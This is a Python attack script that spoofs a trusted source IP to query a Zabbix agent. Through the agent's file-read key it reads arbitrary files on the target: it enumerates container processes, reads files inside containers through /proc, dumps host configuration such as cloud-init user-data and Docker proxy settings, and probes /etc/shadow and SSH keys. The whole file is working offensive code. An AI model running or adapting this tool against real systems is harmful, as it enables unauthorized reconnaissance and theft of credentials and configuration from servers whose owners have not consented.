#!/usr/bin/env python3
import json
import os
import subprocess
import time

from zabbix_spoof import RawTCPClient, get_iface_ipv4, zabbix_query

IFACE = os.environ.get("IFACE", "eth0")
SRC_IP = os.environ.get("ZBX_SRC_IP", "92.53.116.111")
PORT = int(os.environ.get("ZBX_TARGET_PORT", "10050"))


def get(client, target_ip, key, timeout=2.0):
    r = zabbix_query(client, SRC_IP, target_ip, PORT, key, retries=1, response_timeout=timeout)
    body = (r.get("response") or {}).get("body")
    if isinstance(body, str) and len(body) > 8000:
        r["response"]["body"] = body[:8000] + f"...<truncated total={len(body)}>"
    return r


def get_body(client, target_ip, key, timeout=2.0):
    r = get(client, target_ip, key, timeout=timeout)
    return (r.get("response") or {}).get("body"), r


def main():
    print("=== CONTAINER_ENUM_BEGIN ===")
    print("UTC", time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
    own_ip = os.environ.get("OWN_IP") or get_iface_ipv4(IFACE)
    target_ip = os.environ.get("ZBX_TARGET_IP", own_ip)
    print("OWN_IP", own_ip, "TARGET", target_ip, "SRC", SRC_IP)
    client = RawTCPClient(IFACE, own_ip)
    try:
        children_body, r = get_body(client, target_ip, "vfs.file.contents[/proc/1/task/1/children]")
        print("SYSTEMD_CHILDREN", json.dumps(r, ensure_ascii=False))
        children = [int(x) for x in (children_body or "").split() if x.isdigit()]
        shims = []
        for pid in children:
            cg, cgr = get_body(client, target_ip, f"vfs.file.contents[/proc/{pid}/cgroup]")
            if cg and "containerd.service" in cg:
                shims.append(pid)
            if cg and ("docker" in cg or "containerd" in cg):
                print("SHIM_CGROUP", json.dumps({"pid": pid, **cgr}, ensure_ascii=False))
        print("SHIMS", json.dumps(shims))

        container_pids = []
        for shim in shims:
            body, _ = get_body(client, target_ip, f"vfs.file.contents[/proc/{shim}/task/{shim}/children]")
            pids = [int(x) for x in (body or "").split() if x.isdigit()]
            for p in pids:
                container_pids.append((shim, p))
        print("CONTAINER_PIDS", json.dumps(container_pids))
        for shim, pid in container_pids:
            cmd, rcmd = get_body(client, target_ip, f"vfs.file.contents[/proc/{pid}/cmdline]")
            status, rstatus = get_body(client, target_ip, f"vfs.file.contents[/proc/{pid}/status]")
            print("CONTAINER_PROC", json.dumps({
                "shim": shim,
                "pid": pid,
                "cmdline": (cmd or "").replace("\x00", " ").strip()[:400],
                "status_head": (status or "")[:1200],
            }, ensure_ascii=False))
            for path in ("etc/os-release", "etc/hostname", "etc/passwd", "proc/1/cmdline"):
                key = f"vfs.file.contents[/proc/{pid}/root/{path}]"
                rr = get(client, target_ip, key)
                print("CONTAINER_ROOT", json.dumps({"pid": pid, "path": path, **rr}, ensure_ascii=False))

        host_files = [
            "/etc/environment",
            "/etc/default/docker",
            "/etc/default/zabbix-agent",
            "/etc/ssh/sshd_config.d/50-cloud-init.conf",
            "/etc/ssh/sshd_config.d/40-cloud-init.conf",
            "/etc/netplan/00-installer-config.yaml",
            "/etc/systemd/system/docker.service.d/http-proxy.conf",
            "/etc/systemd/system/docker.service.d/override.conf",
            "/var/lib/cloud/seed/nocloud-net/user-data",
            "/var/lib/cloud/seed/nocloud/user-data",
            "/etc/cloud/cloud.cfg.d/99-installer.cfg",
            "/etc/cloud/cloud.cfg.d/90_dpkg.cfg",
        ]
        for path in host_files:
            rr = get(client, target_ip, f"vfs.file.contents[{path}]")
            print("HOST_FILE", json.dumps({"path": path, **rr}, ensure_ascii=False))

        # Permission-only probes for sensitive files; never print their full contents.
        for path in ("/etc/shadow", "/root/.ssh/authorized_keys", "/etc/ssh/ssh_host_ed25519_key"):
            rr = get(client, target_ip, f"vfs.file.contents[{path}]")
            body = (rr.get("response") or {}).get("body", "")
            safe = {
                "path": path,
                "status": rr.get("exchange", {}).get("status"),
                "framed": (rr.get("response") or {}).get("framed"),
                "body_len": len(body) if isinstance(body, str) else None,
                "not_supported": isinstance(body, str) and body.startswith("ZBX_NOTSUPPORTED"),
            }
            print("SENSITIVE_PROBE", json.dumps(safe, ensure_ascii=False))
    finally:
        client.close()
    print("=== CONTAINER_ENUM_DONE ===")


if __name__ == "__main__":
    main()
